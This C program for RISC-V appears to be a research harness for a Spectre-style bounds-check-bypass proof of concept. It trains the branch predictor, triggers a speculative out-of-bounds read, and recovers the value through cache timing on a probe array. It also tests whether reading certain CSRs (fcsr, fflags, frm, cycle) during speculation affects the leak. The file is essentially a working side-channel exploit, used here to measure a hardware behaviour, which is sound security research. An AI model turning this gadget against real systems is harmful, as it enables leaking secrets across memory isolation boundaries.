#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

/* CSRMODE: 0=none 1=fcsr 2=fflags 3=frm 4=cycle(counter, contrast) */
#ifndef CSRMODE
#define CSRMODE 0
#endif

static inline uint64_t rdcycle(void){ uint64_t x; asm volatile("rdcycle %0":"=r"(x)); return x; }

#define STRIDE 4096
#define NLINE  256
static uint8_t probe[NLINE*STRIDE];

#define FLUSHSZ (4*1024*1024)
static uint8_t flushbuf[FLUSHSZ];

static uint8_t data[8192];      /* data[0..15] in-bounds (=0); data[MAL_OFF]=V */
#define MAL_OFF 4096

volatile uint64_t sink;
volatile uint64_t csrsink;
volatile uint64_t vol_zeromask = 0;   /* runtime 0, compiler can't prove it */
volatile uint64_t vol_seed = 0x1234567;
static int LAT=200;

static void bigflush(void){
  volatile uint64_t s=0;
  for(int i=0;i<FLUSHSZ;i+=64) s+=flushbuf[i];
  sink+=s;
}
/* returns 16, but only after a long dependent ALU chain -> late branch resolve,
   no cache flush, so branch-predictor history stays hot */
static inline size_t slowbound(void){
  uint64_t a = vol_seed;
  for(int k=0;k<LAT;k++) a = a*6364136223846793005ULL + 1442695040888963407ULL;
  return (size_t)(16 ^ (a & vol_zeromask));
}
static inline uint64_t timed_load(volatile uint8_t *p){
  uint64_t t0,t1; uint8_t v;
  asm volatile("fence");
  t0=rdcycle(); v=*p; asm volatile("fence"); t1=rdcycle();
  sink+=v; return t1-t0;
}
static inline void gadget(size_t x){
  if(x < slowbound()){                 /* trained-taken; mispredicts for x=MAL_OFF */
    uint8_t val = data[x];
#if CSRMODE==1
    uint64_t cs; asm volatile("csrr %0, fcsr"  :"=r"(cs)::"memory"); csrsink+=cs;
#elif CSRMODE==2
    uint64_t cs; asm volatile("csrr %0, fflags":"=r"(cs)::"memory"); csrsink+=cs;
#elif CSRMODE==3
    uint64_t cs; asm volatile("csrr %0, frm"   :"=r"(cs)::"memory"); csrsink+=cs;
#elif CSRMODE==4
    uint64_t cs; asm volatile("csrr %0, cycle" :"=r"(cs)::"memory"); csrsink+=cs;
#endif
    sink += probe[(size_t)val * STRIDE];   /* transmit load (wrong-path) */
  }
}

int main(int argc,char**argv){
  int V      = argc>1?atoi(argv[1]):42;
  int CTRL   = argc>2?atoi(argv[2]):180;
  int NTRIAL = argc>3?atoi(argv[3]):40;
  int THRESH = argc>4?atoi(argv[4]):90;
  int NTRAIN = argc>5?atoi(argv[5]):20;
  LAT        = argc>6?atoi(argv[6]):200;
  int INBOUND= argc>7?atoi(argv[7]):0;  /* 1 => positive control: attack x in-bounds */

  memset(flushbuf,1,sizeof flushbuf);
  memset(probe,1,sizeof probe);
  memset(data,0,sizeof data);
  data[MAL_OFF]=(uint8_t)V;
  data[8]=(uint8_t)V;              /* for in-bound positive control (x=8<16) */

  uint64_t fc; asm volatile("csrr %0, fcsr":"=r"(fc)::"memory");
  printf("csrmode=%d fcsr_arch=%llu V=%d CTRL=%d NTRIAL=%d THRESH=%d NTRAIN=%d LAT=%d INBOUND=%d\n",
         CSRMODE,(unsigned long long)fc,V,CTRL,NTRIAL,THRESH,NTRAIN,LAT,INBOUND);

  size_t attack_x = INBOUND ? (size_t)8 : (size_t)MAL_OFF;

  int hitV=0, hitC=0; long sumV=0,sumC=0; uint64_t minV=~0ull;
  for(int t=0;t<NTRIAL;t++){
    bigflush();                                    /* evict probe (V line clear) */
    for(int k=0;k<NTRAIN;k++) gadget((size_t)(k & 15));  /* train -> taken, hot */
    gadget(attack_x);                              /* attack: hot predictor, wide window */
    uint64_t lv=timed_load(&probe[V*STRIDE]);
    uint64_t lc=timed_load(&probe[CTRL*STRIDE]);
    sumV+=lv; sumC+=lc; if(lv<minV)minV=lv;
    if(lv<THRESH) hitV++;
    if(lc<THRESH) hitC++;
  }
  printf("RESULT csrmode=%d INBOUND=%d LAT=%d hitV=%d/%d hitC=%d/%d avgLatV=%ld avgLatC=%ld minV=%llu\n",
         CSRMODE,INBOUND,LAT,hitV,NTRIAL,hitC,NTRIAL,sumV/NTRIAL,sumC/NTRIAL,(unsigned long long)minV);
  return 0;
}
